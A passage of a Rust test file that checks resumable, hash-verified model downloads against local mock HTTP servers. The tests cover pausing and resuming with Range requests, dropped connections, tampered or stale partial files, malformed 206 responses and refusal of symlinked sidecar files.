            persisted_bytes,
            expected_bytes,
        } => {
            assert_eq!(partial_path, expected_part);
            assert_eq!(meta_path, expected_meta);
            assert_eq!(expected_bytes, Some(total_len as u64));
            assert!(
                persisted_bytes >= 32 * 1024 && persisted_bytes < total_len as u64,
                "expected mid-stream pause in [32768, {total_len}), got {persisted_bytes}"
            );
            persisted_bytes
        }
        other => panic!("expected ModelDownloadOutcome::Paused, got {other:?}"),
    };

    assert!(
        !dest.exists(),
        "destination must not appear while download is paused"
    );
    let on_disk_partial = std::fs::read(&expected_part).expect(".part file must be preserved");
    assert_eq!(on_disk_partial.len() as u64, persisted_bytes);
    assert_eq!(
        on_disk_partial.as_slice(),
        &payload[..persisted_bytes as usize]
    );

    let meta_json = std::fs::read_to_string(&expected_meta).expect(".part.meta.json must exist");
    let meta: PartialDownloadMetadata = serde_json::from_str(&meta_json).unwrap();
    let expected_prefix_sha = format!("{:x}", Sha256::digest(&on_disk_partial));
    assert_eq!(meta.schema_version, PARTIAL_DOWNLOAD_META_SCHEMA_VERSION);
    assert_eq!(meta.persisted_bytes, persisted_bytes);
    assert_eq!(meta.expected_sha256, expected_sha);
    assert_eq!(meta.prefix_sha256, expected_prefix_sha);
    assert_eq!(meta.etag.as_deref(), Some("\"v1-strong-etag\""));

    // Verify resumed progress bar formatting uses session-only throughput (`AGENTS.md` Rule 4).
    let bar = format_resumed_download_progress_bar(
        75 * 1024 * 1024,
        50 * 1024 * 1024,
        100 * 1024 * 1024,
        5.0,
    );
    assert!(bar.contains("75.0%"), "bar: {bar}");
    assert!(
        bar.contains("5.0 MiB/s"),
        "session throughput must be (75-50)/5 = 5.0 MiB/s: {bar}"
    );
    assert!(bar.contains("[resumed @ 50.0 MiB]"), "bar: {bar}");

    // 2. Resume via HTTP `206 Partial Content`: sends `Range` + `If-Range`, streams only tail,
    //    verifies full-file SHA-256, promotes atomically to `dest`, and unlinks `.part` & `.part.meta.json`.
    let resume_ctrl = DownloadControl::new();
    let completed_outcome =
        download_verified_model_file_with_control(&spec, &dest, Some(0), Some(&resume_ctrl))
            .await
            .expect("HTTP 206 resume must succeed");

    assert_eq!(
        completed_outcome,
        ModelDownloadOutcome::Completed {
            path: dest.clone(),
            total_bytes: total_len as u64,
            resumed_from_bytes: persisted_bytes,
            sha256: expected_sha.clone(),
            from_cache: false,
        }
    );
    assert_eq!(resume_ctrl.resumed_from_bytes(), persisted_bytes);
    assert_eq!(resume_ctrl.downloaded_bytes(), total_len as u64);
    assert_eq!(std::fs::read(&dest).unwrap(), payload);
    assert_eq!(sha256_file(&dest).unwrap(), expected_sha);
    assert!(
        !expected_part.exists(),
        ".part must be gone after atomic promotion"
    );
    assert!(
        !expected_meta.exists(),
        ".part.meta.json must be unlinked after promotion"
    );

    {
        let reqs = seen_requests.lock().unwrap();
        assert_eq!(reqs.len(), 2);
        let second_req_lower = reqs[1].to_ascii_lowercase();
        assert!(
            second_req_lower.contains(&format!("range: bytes={persisted_bytes}-")),
            "second request missing Range header: {}",
            reqs[1]
        );
        assert!(
            second_req_lower.contains("if-range: \"v1-strong-etag\""),
            "second request missing If-Range header: {}",
            reqs[1]
        );
    }

    // 3. Also verify 100%-already-downloaded `.part` + `.part.meta.json` promotes with 0 network bytes!
    let zero_net_dest = dir.path().join("complete-in-part.gguf");
    let zero_net_part = partial_download_path(&zero_net_dest);
    let zero_net_meta = partial_download_meta_path(&zero_net_dest);
    std::fs::write(&zero_net_part, &payload).unwrap();
    let full_meta = PartialDownloadMetadata {
        schema_version: PARTIAL_DOWNLOAD_META_SCHEMA_VERSION,
        url: "http://127.0.0.1:9/unreachable-zero-net.gguf".to_string(),
        file_name: "complete-in-part.gguf".to_string(),
        expected_sha256: expected_sha.clone(),
        expected_size_bytes: Some(total_len as u64),
        etag: None,
        last_modified: None,
        persisted_bytes: total_len as u64,
        prefix_sha256: expected_sha.clone(),
    };
    std::fs::write(&zero_net_meta, serde_json::to_vec(&full_meta).unwrap()).unwrap();
    let zero_net_spec = VerifiedDownloadSpec {
        id: "test/complete-in-part".to_string(),
        file_name: "complete-in-part.gguf".to_string(),
        url: "http://127.0.0.1:9/unreachable-zero-net.gguf".to_string(),
        expected_sha256: expected_sha.clone(),
        expected_size_bytes: Some(total_len as u64),
        enforce_disk_reserve: false,
        simulated_free_disk_mb: None,
    };
    let promoted =
        download_verified_model_file_with_control(&zero_net_spec, &zero_net_dest, Some(0), None)
            .await
            .expect("100%-complete verified .part must promote with 0 network bytes");
    assert_eq!(
        promoted,
        ModelDownloadOutcome::Completed {
            path: zero_net_dest.clone(),
            total_bytes: total_len as u64,
            resumed_from_bytes: total_len as u64,
            sha256: expected_sha,
            from_cache: true,
        }
    );
    assert!(!zero_net_part.exists());
    assert!(!zero_net_meta.exists());
    server.abort();
}

#[tokio::test]
async fn mid_stream_connection_drop_preserves_verified_partial_and_resumes_via_http_206() {
    use super::{
        download_verified_model_file_with_control, partial_download_meta_path,
        partial_download_path, ModelDownloadOutcome, PartialDownloadMetadata, VerifiedDownloadSpec,
    };
    use tokio::io::AsyncWriteExt;
    use tokio::net::TcpListener;

    let total_len = 65_536usize;
    let drop_at = 20_000usize;
    let (payload, expected_sha) = synthetic_model_payload(total_len, 19);

    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let srv_payload = payload.clone();
    let server = tokio::spawn(async move {
        // Attempt 1: send Content-Length: 65536, write 20,000 bytes, then drop TCP socket!
        if let Ok((mut stream, _)) = listener.accept().await {
            let _ = read_http_request_headers(&mut stream).await;
            let hdr = format!(
                "HTTP/1.1 200 OK\r\nAccept-Ranges: bytes\r\nETag: \"drop-test\"\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                srv_payload.len()
            );
            let _ = stream.write_all(hdr.as_bytes()).await;
            let _ = stream.write_all(&srv_payload[..drop_at]).await;
            let _ = stream.flush().await;
            drop(stream);
        }
        // Attempt 2: honor `Range: bytes=20000-` with HTTP 206 Partial Content!
        if let Ok((mut stream, _)) = listener.accept().await {
            let raw_req = read_http_request_headers(&mut stream).await;
            let offset = parse_range_start_from_http_request(&raw_req)
                .expect("retry after connection drop must send Range header");
            assert_eq!(offset, drop_at);
            let tail = &srv_payload[offset..];
            let hdr = format!(
                "HTTP/1.1 206 Partial Content\r\nContent-Range: bytes {}-{}/{}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                offset,
                srv_payload.len() - 1,
                srv_payload.len(),
                tail.len()
            );
            let _ = stream.write_all(hdr.as_bytes()).await;
            let _ = stream.write_all(tail).await;
            let _ = stream.flush().await;
        }
    });

    let dir = tempfile::tempdir().unwrap();
    let dest = dir.path().join("drop-resume.gguf");
    let part_path = partial_download_path(&dest);
    let meta_path = partial_download_meta_path(&dest);
    let spec = VerifiedDownloadSpec {
        id: "test/drop-resume".to_string(),
        file_name: "drop-resume.gguf".to_string(),
        url: format!("http://{addr}/drop-resume.gguf"),
        expected_sha256: expected_sha.clone(),
        expected_size_bytes: Some(total_len as u64),
        enforce_disk_reserve: false,
        simulated_free_disk_mb: None,
    };

    let err = download_verified_model_file_with_control(&spec, &dest, Some(0), None)
        .await
        .expect_err("mid-stream connection drop must fail first attempt");
    let err_msg = format!("{err:#}");
    assert!(
        err_msg.contains(&format!(
            "partial download saved ({drop_at} bytes); re-run to resume"
        )),
        "expected resumable partial diagnostic, got: {err_msg}"
    );
    assert!(!dest.exists());
    assert_eq!(std::fs::read(&part_path).unwrap(), &payload[..drop_at]);
    let saved_meta: PartialDownloadMetadata =
        serde_json::from_slice(&std::fs::read(&meta_path).unwrap()).unwrap();
    assert_eq!(saved_meta.persisted_bytes, drop_at as u64);
    assert_eq!(
        saved_meta.prefix_sha256,
        format!("{:x}", Sha256::digest(&payload[..drop_at]))
    );

    let outcome = download_verified_model_file_with_control(&spec, &dest, Some(0), None)
        .await
        .expect("retry after mid-stream connection drop must resume cleanly via 206");
    assert_eq!(
        outcome,
        ModelDownloadOutcome::Completed {
            path: dest.clone(),
            total_bytes: total_len as u64,
            resumed_from_bytes: drop_at as u64,
            sha256: expected_sha,
            from_cache: false,
        }
    );
    assert_eq!(std::fs::read(&dest).unwrap(), payload);
    assert!(!part_path.exists());
    assert!(!meta_path.exists());
    server.abort();
}

#[tokio::test]
async fn server_ignoring_range_with_200_ok_or_416_truncates_and_completes_without_double_appending()
{
    use super::{
        download_verified_model_file_with_control, partial_download_meta_path,
        partial_download_path, ModelDownloadOutcome, PartialDownloadMetadata, VerifiedDownloadSpec,
        PARTIAL_DOWNLOAD_META_SCHEMA_VERSION,
    };
    use tokio::io::AsyncWriteExt;
    use tokio::net::TcpListener;

    let total_len = 49_152usize;
    let seed_prefix_len = 16_384usize;
    let (payload, expected_sha) = synthetic_model_payload(total_len, 41);

    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let srv_payload = payload.clone();
    let server = tokio::spawn(async move {
        // Request 1 (Case B): receives `Range: bytes=16384-` and ignores it, returning `200 OK` + full body!
        if let Ok((mut stream, _)) = listener.accept().await {
            let raw_req = read_http_request_headers(&mut stream).await;
            assert_eq!(
                parse_range_start_from_http_request(&raw_req),
                Some(seed_prefix_len)
            );
            let hdr = format!(
                "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                srv_payload.len()
            );
            let _ = stream.write_all(hdr.as_bytes()).await;
            let _ = stream.write_all(&srv_payload).await;
            let _ = stream.flush().await;
        }
        // Request 2 (Case C step 1): receives `Range` and replies `416 Range Not Satisfiable`.
        if let Ok((mut stream, _)) = listener.accept().await {
            let raw_req = read_http_request_headers(&mut stream).await;
            assert_eq!(
                parse_range_start_from_http_request(&raw_req),
                Some(seed_prefix_len)
            );
            let _ = stream
                .write_all(
                    b"HTTP/1.1 416 Range Not Satisfiable\r\nContent-Length: 0\r\nConnection: close\r\n\r\n",
                )
                .await;
        }
        // Request 3 (Case C step 2): clean retry WITHOUT `Range`, replies `200 OK` + full body.
        if let Ok((mut stream, _)) = listener.accept().await {
            let raw_req = read_http_request_headers(&mut stream).await;
            assert_eq!(
                parse_range_start_from_http_request(&raw_req),
                None,
                "416 fallback retry must omit Range header"
            );
            let hdr = format!(
                "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                srv_payload.len()
            );
            let _ = stream.write_all(hdr.as_bytes()).await;
            let _ = stream.write_all(&srv_payload).await;
            let _ = stream.flush().await;
        }
    });

    let dir = tempfile::tempdir().unwrap();
    let seed_partial = |dest: &std::path::Path, fname: &str, url: &str| {
        let part = partial_download_path(dest);
        let meta_p = partial_download_meta_path(dest);
        std::fs::write(&part, &payload[..seed_prefix_len]).unwrap();
        let meta = PartialDownloadMetadata {
            schema_version: PARTIAL_DOWNLOAD_META_SCHEMA_VERSION,
            url: url.to_string(),
            file_name: fname.to_string(),
            expected_sha256: expected_sha.clone(),
            expected_size_bytes: Some(total_len as u64),
            etag: Some("\"old-etag\"".to_string()),
            last_modified: None,
            persisted_bytes: seed_prefix_len as u64,
            prefix_sha256: format!("{:x}", Sha256::digest(&payload[..seed_prefix_len])),
        };
        std::fs::write(&meta_p, serde_json::to_vec(&meta).unwrap()).unwrap();
    };

    // Case B: Server returns `200 OK` ignoring `Range` -> truncates `.part` to 0, no double-append!
    let dest_200 = dir.path().join("ignore-range-200.gguf");
    let url_200 = format!("http://{addr}/ignore-range-200.gguf");
    seed_partial(&dest_200, "ignore-range-200.gguf", &url_200);
    let spec_200 = VerifiedDownloadSpec {
        id: "test/ignore-range-200".to_string(),
        file_name: "ignore-range-200.gguf".to_string(),
        url: url_200,
        expected_sha256: expected_sha.clone(),
        expected_size_bytes: Some(total_len as u64),
        enforce_disk_reserve: false,
        simulated_free_disk_mb: None,
    };
    let out_200 = download_verified_model_file_with_control(&spec_200, &dest_200, Some(0), None)
        .await
        .expect("200 OK fallback must truncate .part and complete");
    assert_eq!(
        out_200,
        ModelDownloadOutcome::Completed {
            path: dest_200.clone(),
            total_bytes: total_len as u64,
            resumed_from_bytes: 0,
            sha256: expected_sha.clone(),
            from_cache: false,
        }
    );
    assert_eq!(std::fs::read(&dest_200).unwrap(), payload);
    assert!(!partial_download_path(&dest_200).exists());
    assert!(!partial_download_meta_path(&dest_200).exists());

    // Case C: Server returns `416 Range Not Satisfiable` -> removes stale `.part` and retries once from 0!
    let dest_416 = dir.path().join("fallback-416.gguf");
    let url_416 = format!("http://{addr}/fallback-416.gguf");
    seed_partial(&dest_416, "fallback-416.gguf", &url_416);
    let spec_416 = VerifiedDownloadSpec {
        id: "test/fallback-416".to_string(),
        file_name: "fallback-416.gguf".to_string(),
        url: url_416,
        expected_sha256: expected_sha.clone(),
        expected_size_bytes: Some(total_len as u64),
        enforce_disk_reserve: false,
        simulated_free_disk_mb: None,
    };
    let out_416 = download_verified_model_file_with_control(&spec_416, &dest_416, Some(0), None)
        .await
        .expect("416 fallback must retry from byte 0 and complete");
    assert_eq!(
        out_416,
        ModelDownloadOutcome::Completed {
            path: dest_416.clone(),
            total_bytes: total_len as u64,
            resumed_from_bytes: 0,
            sha256: expected_sha,
            from_cache: false,
        }
    );
    assert_eq!(std::fs::read(&dest_416).unwrap(), payload);
    assert!(!partial_download_path(&dest_416).exists());
    assert!(!partial_download_meta_path(&dest_416).exists());
    server.abort();
}

#[tokio::test]
async fn tampered_partial_or_wrong_expected_sha256_discards_part_and_redownloads_from_zero() {
    use super::{
        download_verified_model_file_with_control, partial_download_meta_path,
        partial_download_path, DownloadControl, ModelDownloadOutcome, PartialDownloadMetadata,
        VerifiedDownloadSpec, PARTIAL_DOWNLOAD_META_SCHEMA_VERSION,
    };
    use tokio::io::AsyncWriteExt;
    use tokio::net::TcpListener;

    let total_len = 32_768usize;
    let prefix_len = 12_288usize;
    let (payload_a, sha_a) = synthetic_model_payload(total_len, 99);
    let (payload_b, sha_b) = synthetic_model_payload(total_len, 177);

    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let srv_a = payload_a.clone();
    let srv_b = payload_b.clone();

    let server = tokio::spawn(async move {
        // 1. Tampered `.part` (`prefix_sha256` mismatch) MUST NOT send `Range:`!
        if let Ok((mut stream, _)) = listener.accept().await {
            let raw_req = read_http_request_headers(&mut stream).await;
            assert_eq!(
                parse_range_start_from_http_request(&raw_req),
                None,
                "tampered .part must be discarded before network request (no Range header allowed): {raw_req}"
            );
            let hdr = format!(
                "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                srv_a.len()
            );
            let _ = stream.write_all(hdr.as_bytes()).await;
            let _ = stream.write_all(&srv_a).await;
        }
        // 2. Mismatched `expected_sha256` (different model version) MUST NOT send `Range:`!
        if let Ok((mut stream, _)) = listener.accept().await {
            let raw_req = read_http_request_headers(&mut stream).await;
            assert_eq!(
                parse_range_start_from_http_request(&raw_req),
                None,
                "stale .part from different expected_sha256 must be discarded before network request: {raw_req}"
            );
            let hdr = format!(
                "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                srv_b.len()
            );
            let _ = stream.write_all(hdr.as_bytes()).await;
            let _ = stream.write_all(&srv_b).await;
        }
        // 3. Cancel mid-stream test: send chunks until client cancels.
        if let Ok((mut stream, _)) = listener.accept().await {
            let _ = read_http_request_headers(&mut stream).await;
            let hdr = format!(
                "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                srv_a.len()
            );
            let _ = stream.write_all(hdr.as_bytes()).await;
            for chunk in srv_a.chunks(2048) {
                if stream.write_all(chunk).await.is_err() {
                    break;
                }
                let _ = stream.flush().await;
                tokio::time::sleep(std::time::Duration::from_millis(2)).await;
            }
        }
    });

    let dir = tempfile::tempdir().unwrap();

    // Case 1: Tampered `.part` bytes (flipping one byte invalidates `prefix_sha256`).
    let dest_tampered = dir.path().join("tampered-prefix.gguf");
    let part_tampered = partial_download_path(&dest_tampered);
    let meta_tampered = partial_download_meta_path(&dest_tampered);
    let mut corrupted_prefix = payload_a[..prefix_len].to_vec();
    corrupted_prefix[123] ^= 0xFF;
    std::fs::write(&part_tampered, &corrupted_prefix).unwrap();
    let valid_prefix_meta = PartialDownloadMetadata {
        schema_version: PARTIAL_DOWNLOAD_META_SCHEMA_VERSION,
        url: format!("http://{addr}/tampered-prefix.gguf"),
        file_name: "tampered-prefix.gguf".to_string(),
        expected_sha256: sha_a.clone(),
        expected_size_bytes: Some(total_len as u64),
        etag: None,
        last_modified: None,
        persisted_bytes: prefix_len as u64,
        prefix_sha256: format!("{:x}", Sha256::digest(&payload_a[..prefix_len])),
    };
    std::fs::write(
        &meta_tampered,
        serde_json::to_vec(&valid_prefix_meta).unwrap(),
    )
    .unwrap();

    let spec_a = VerifiedDownloadSpec {
        id: "test/tampered-prefix".to_string(),
        file_name: "tampered-prefix.gguf".to_string(),
        url: format!("http://{addr}/tampered-prefix.gguf"),
        expected_sha256: sha_a.clone(),
        expected_size_bytes: Some(total_len as u64),
        enforce_disk_reserve: false,
        simulated_free_disk_mb: None,
    };
    let out_tampered =
        download_verified_model_file_with_control(&spec_a, &dest_tampered, Some(0), None)
            .await
            .expect("tampered .part must be discarded and re-downloaded cleanly from 0");
    assert_eq!(
        out_tampered,
        ModelDownloadOutcome::Completed {
            path: dest_tampered.clone(),
            total_bytes: total_len as u64,
            resumed_from_bytes: 0,
            sha256: sha_a.clone(),
            from_cache: false,
        }
    );
    assert_eq!(std::fs::read(&dest_tampered).unwrap(), payload_a);

    // Case 2: `.part` belongs to model version A (`sha_a`), caller requests version B (`sha_b`).
    let dest_ver = dir.path().join("version-switch.gguf");
    std::fs::write(partial_download_path(&dest_ver), &payload_a[..prefix_len]).unwrap();
    let meta_ver_a = PartialDownloadMetadata {
        schema_version: PARTIAL_DOWNLOAD_META_SCHEMA_VERSION,
        url: format!("http://{addr}/version-switch.gguf"),
        file_name: "version-switch.gguf".to_string(),
        expected_sha256: sha_a.clone(),
        expected_size_bytes: Some(total_len as u64),
        etag: None,
        last_modified: None,
        persisted_bytes: prefix_len as u64,
        prefix_sha256: format!("{:x}", Sha256::digest(&payload_a[..prefix_len])),
    };
    std::fs::write(
        partial_download_meta_path(&dest_ver),
        serde_json::to_vec(&meta_ver_a).unwrap(),
    )
    .unwrap();

    let spec_b = VerifiedDownloadSpec {
        id: "test/version-switch".to_string(),
        file_name: "version-switch.gguf".to_string(),
        url: format!("http://{addr}/version-switch.gguf"),
        expected_sha256: sha_b.clone(),
        expected_size_bytes: Some(total_len as u64),
        enforce_disk_reserve: false,
        simulated_free_disk_mb: None,
    };
    let out_ver = download_verified_model_file_with_control(&spec_b, &dest_ver, Some(0), None)
        .await
        .expect("stale version .part must be discarded and replaced by fresh download");
    assert_eq!(
        out_ver,
        ModelDownloadOutcome::Completed {
            path: dest_ver.clone(),
            total_bytes: total_len as u64,
            resumed_from_bytes: 0,
            sha256: sha_b,
            from_cache: false,
        }
    );
    assert_eq!(std::fs::read(&dest_ver).unwrap(), payload_b);

    // Case 3: Cooperative cancel (`request_cancel`) deletes `.part` + `.part.meta.json` and leaves `dest` untouched.
    let dest_cancel = dir.path().join("cancel-clean.gguf");
    let old_sentinel = b"EXISTING_MODEL_MUST_SURVIVE_CANCEL".to_vec();
    std::fs::write(&dest_cancel, &old_sentinel).unwrap();
    let cancel_ctrl = DownloadControl::new();
    let cancel_flag = std::sync::Arc::clone(&cancel_ctrl.cancel_requested);
    let cancel_ctrl = cancel_ctrl.with_progress_observer(move |dl, _| {
        if dl >= 4096 {
            cancel_flag.store(true, std::sync::atomic::Ordering::SeqCst);
        }
    });
    let spec_cancel = VerifiedDownloadSpec {
        id: "test/cancel-clean".to_string(),
        file_name: "cancel-clean.gguf".to_string(),
        url: format!("http://{addr}/cancel-clean.gguf"),
        expected_sha256: sha_a,
        expected_size_bytes: Some(total_len as u64),
        enforce_disk_reserve: false,
        simulated_free_disk_mb: None,
    };
    let cancel_err = download_verified_model_file_with_control(
        &spec_cancel,
        &dest_cancel,
        Some(0),
        Some(&cancel_ctrl),
    )
    .await
    .expect_err("cancelled download must fail closed");
    assert!(cancel_err.to_string().contains("cancelled"));
    assert_eq!(std::fs::read(&dest_cancel).unwrap(), old_sentinel);
    assert!(!partial_download_path(&dest_cancel).exists());
    assert!(!partial_download_meta_path(&dest_cancel).exists());
    server.abort();
}

#[tokio::test]
async fn malformed_http_206_content_range_fails_closed_without_corrupting_dest_or_part() {
    use super::{
        download_verified_model_file_with_control, partial_download_meta_path,
        partial_download_path, PartialDownloadMetadata, VerifiedDownloadSpec,
        PARTIAL_DOWNLOAD_META_SCHEMA_VERSION,
    };
    use tokio::io::AsyncWriteExt;
    use tokio::net::TcpListener;

    let total_len = 32_768usize;
    let prefix_len = 8_192usize;
    let (payload, expected_sha) = synthetic_model_payload(total_len, 63);

    let bad_headers = [
        // Wrong start offset (4096 instead of 8192)
        "HTTP/1.1 206 Partial Content\r\nContent-Range: bytes 4096-32767/32768\r\nContent-Length: 28672\r\nConnection: close\r\n\r\n",
        // Missing Content-Range header altogether
        "HTTP/1.1 206 Partial Content\r\nContent-Length: 24576\r\nConnection: close\r\n\r\n",
        // Mismatched total size (65536 instead of 32768)
        "HTTP/1.1 206 Partial Content\r\nContent-Range: bytes 8192-65535/65536\r\nContent-Length: 57344\r\nConnection: close\r\n\r\n",
    ];

    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let server = tokio::spawn(async move {
        for bad_hdr in bad_headers {
            if let Ok((mut stream, _)) = listener.accept().await {
                let _ = read_http_request_headers(&mut stream).await;
                let _ = stream.write_all(bad_hdr.as_bytes()).await;
                let _ = stream.write_all(&[0xEEu8; 1024]).await;
                let _ = stream.flush().await;
            }
        }
    });

    let dir = tempfile::tempdir().unwrap();
    let dest = dir.path().join("malformed-206.gguf");
    let existing_dest_bytes = b"VALID_EXISTING_GGUF_SENTINEL_DO_NOT_CORRUPT".repeat(12);
    std::fs::write(&dest, &existing_dest_bytes).unwrap();

    let part_path = partial_download_path(&dest);
    let meta_path = partial_download_meta_path(&dest);
    let valid_prefix = payload[..prefix_len].to_vec();
    std::fs::write(&part_path, &valid_prefix).unwrap();
    let prefix_sha = format!("{:x}", Sha256::digest(&valid_prefix));
    let meta = PartialDownloadMetadata {
        schema_version: PARTIAL_DOWNLOAD_META_SCHEMA_VERSION,
        url: format!("http://{addr}/malformed-206.gguf"),
        file_name: "malformed-206.gguf".to_string(),
        expected_sha256: expected_sha.clone(),
        expected_size_bytes: Some(total_len as u64),
        etag: None,
        last_modified: None,
        persisted_bytes: prefix_len as u64,
        prefix_sha256: prefix_sha,
    };
    std::fs::write(&meta_path, serde_json::to_vec(&meta).unwrap()).unwrap();

    let spec = VerifiedDownloadSpec {
        id: "test/malformed-206".to_string(),
        file_name: "malformed-206.gguf".to_string(),
        url: format!("http://{addr}/malformed-206.gguf"),
        expected_sha256: expected_sha,
        expected_size_bytes: Some(total_len as u64),
        enforce_disk_reserve: false,
        simulated_free_disk_mb: None,
    };

    for idx in 0..3 {
        let err = download_verified_model_file_with_control(&spec, &dest, Some(0), None)
            .await
            .expect_err("malformed HTTP 206 Content-Range must fail closed");
        let msg = format!("{err:#}");
        assert!(
            msg.contains("206") || msg.contains("Content-Range"),
            "case {idx}: unexpected error diagnostic: {msg}"
        );
        assert_eq!(
            std::fs::read(&dest).unwrap(),
            existing_dest_bytes,
            "case {idx}: pre-existing dest must remain completely untouched"
        );
        assert_eq!(
            std::fs::read(&part_path).unwrap(),
            valid_prefix,
            "case {idx}: existing verified .part prefix must not be overwritten by malformed 206"
        );
    }
    server.abort();
}

#[cfg(unix)]
#[tokio::test]
async fn symlink_partial_or_meta_sidecar_is_refused_fail_closed_nofollow() {
    use super::{
        download_verified_model_file_with_control, partial_download_meta_path,
        partial_download_path, VerifiedDownloadSpec,
    };

    let dir = tempfile::tempdir().unwrap();
    let outside_secret = dir.path().join("outside_secret.bin");
    std::fs::write(&outside_secret, b"SENSITIVE_HOST_FILE").unwrap();

    let models_dir = dir.path().join("models");
    std::fs::create_dir_all(&models_dir).unwrap();
    let dest = models_dir.join("nofollow-guard.gguf");
    let part_path = partial_download_path(&dest);
    let meta_path = partial_download_meta_path(&dest);

    let spec = VerifiedDownloadSpec {
        id: "test/nofollow-guard".to_string(),
        file_name: "nofollow-guard.gguf".to_string(),
        url: "http://127.0.0.1:9/must-not-connect.gguf".to_string(),
        expected_sha256: "b".repeat(64),
        expected_size_bytes: Some(4096),
        enforce_disk_reserve: false,
        simulated_free_disk_mb: None,
    };

    // 1. Live symlink at `<dest>.part` -> refused before network without unlinking or modifying target!
    std::os::unix::fs::symlink(&outside_secret, &part_path).unwrap();
    let err_part = download_verified_model_file_with_control(&spec, &dest, Some(0), None)
        .await
        .expect_err("symlinked <dest>.part must fail closed");
    assert!(
        err_part
            .to_string()
            .to_ascii_lowercase()
            .contains("symlink"),
        "expected symlink refusal, got: {err_part:#}"
    );
    assert!(
        std::fs::symlink_metadata(&part_path)
            .unwrap()
            .file_type()
            .is_symlink(),
        "symlink at <dest>.part must not be unlinked"
    );
    assert_eq!(
        std::fs::read(&outside_secret).unwrap(),
        b"SENSITIVE_HOST_FILE"
    );
    std::fs::remove_file(&part_path).unwrap();

    // 2. Dangling symlink at `<dest>.part` -> refused without creating target through symlink!
    let dangling_target = dir.path().join("dangling_never_create.bin");
    std::os::unix::fs::symlink(&dangling_target, &part_path).unwrap();
    let err_dangling = download_verified_model_file_with_control(&spec, &dest, Some(0), None)
        .await
        .expect_err("dangling symlink at <dest>.part must fail closed");
    assert!(err_dangling
        .to_string()
        .to_ascii_lowercase()
        .contains("symlink"));
    assert!(
        !dangling_target.exists(),
        "dangling symlink target must never be created"
    );
    std::fs::remove_file(&part_path).unwrap();

    // 3. Symlink at `<dest>.part.meta.json` -> refused fail-closed without unlinking or modifying target!
    std::os::unix::fs::symlink(&outside_secret, &meta_path).unwrap();
    let err_meta = download_verified_model_file_with_control(&spec, &dest, Some(0), None)
        .await
        .expect_err("symlinked <dest>.part.meta.json must fail closed");
    assert!(
        err_meta
            .to_string()
            .to_ascii_lowercase()
            .contains("symlink"),
        "expected symlink refusal on .part.meta.json, got: {err_meta:#}"
    );
    assert!(
        std::fs::symlink_metadata(&meta_path)
            .unwrap()
            .file_type()
            .is_symlink(),
        "symlink at <dest>.part.meta.json must not be unlinked"
    );
    assert_eq!(
        std::fs::read(&outside_secret).unwrap(),
        b"SENSITIVE_HOST_FILE"
    );
}

#[tokio::test]
async fn production_download_wrappers_pause_cooperatively_and_resume_via_http_206() {
    use super::{
        active_production_download_control, active_production_download_count,
        download_model_spec_with_options, download_verified_model_file, partial_download_meta_path,
        partial_download_path, request_pause_active_downloads, with_ambient_download_control,
        BootModelSpec, DownloadControl, DownloadPausedError, PartialDownloadMetadata,
        VerifiedDownloadSpec, PARTIAL_DOWNLOAD_META_SCHEMA_VERSION, SHIPPED_BOOT_MODEL_ID,
    };
    use tokio::io::AsyncWriteExt;
    use tokio::net::TcpListener;

    // Hold shared state lock so process-wide active-download / shutdown tests do not
    // collide with concurrent `EnvGuard` / `ExecGuard` test threads.
    let _exec = crate::test_support::ExecGuard::hold();
    struct ResetShutdownOnDrop;
    impl Drop for ResetShutdownOnDrop {
        fn drop(&mut self) {
            crate::reset_shutdown_for_test();
        }
    }
    let _reset_shutdown = ResetShutdownOnDrop;

    let total_len = 128 * 1024usize;
    let first_burst_len = 48 * 1024usize;
    let (payload, expected_sha) = synthetic_model_payload(total_len, 53);

    // =========================================================================
    // 1. Production `download_verified_model_file` paused mid-stream via
    //    `request_pause_active_downloads()` + `active_production_download_control()`,
    //    then resumed via HTTP `206 Partial Content` on second production call.
    // =========================================================================
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let seen_ranges = std::sync::Arc::new(std::sync::Mutex::new(Vec::<Option<usize>>::new()));
    let seen_ranges_srv = std::sync::Arc::clone(&seen_ranges);
    let (burst_sent_tx, burst_sent_rx) = tokio::sync::oneshot::channel::<()>();
    let srv_payload = payload.clone();

    let server = tokio::spawn(async move {
        let mut burst_tx_opt = Some(burst_sent_tx);
        for _ in 0..2 {
            let Ok((mut stream, _)) = listener.accept().await else {
                break;
            };
            let raw_req = read_http_request_headers(&mut stream).await;
            let range_start = parse_range_start_from_http_request(&raw_req);
            seen_ranges_srv.lock().unwrap().push(range_start);

            match range_start {
                None => {
                    let hdr = format!(
                        "HTTP/1.1 200 OK\r\nAccept-Ranges: bytes\r\nETag: \"prod-wrapper-v1\"\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                        srv_payload.len()
                    );
                    let _ = stream.write_all(hdr.as_bytes()).await;
                    let _ = stream.write_all(&srv_payload[..first_burst_len]).await;
                    let _ = stream.flush().await;
                    if let Some(tx) = burst_tx_opt.take() {
                        let _ = tx.send(());
                    }
                    // Hold connection open simulating an in-flight/slow network stream:
                    // `request_pause_active_downloads()` must wake `stream.next()` immediately!
                    tokio::time::sleep(std::time::Duration::from_secs(10)).await;
                }
                Some(offset) => {
                    let slice = &srv_payload[offset..];
                    let hdr = format!(
                        "HTTP/1.1 206 Partial Content\r\nAccept-Ranges: bytes\r\nETag: \"prod-wrapper-v1\"\r\nContent-Range: bytes {}-{}/{}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                        offset,
                        srv_payload.len() - 1,
                        srv_payload.len(),
                        slice.len()
                    );
                    let _ = stream.write_all(hdr.as_bytes()).await;
                    let _ = stream.write_all(slice).await;
                    let _ = stream.flush().await;
                }
            }
        }
    });

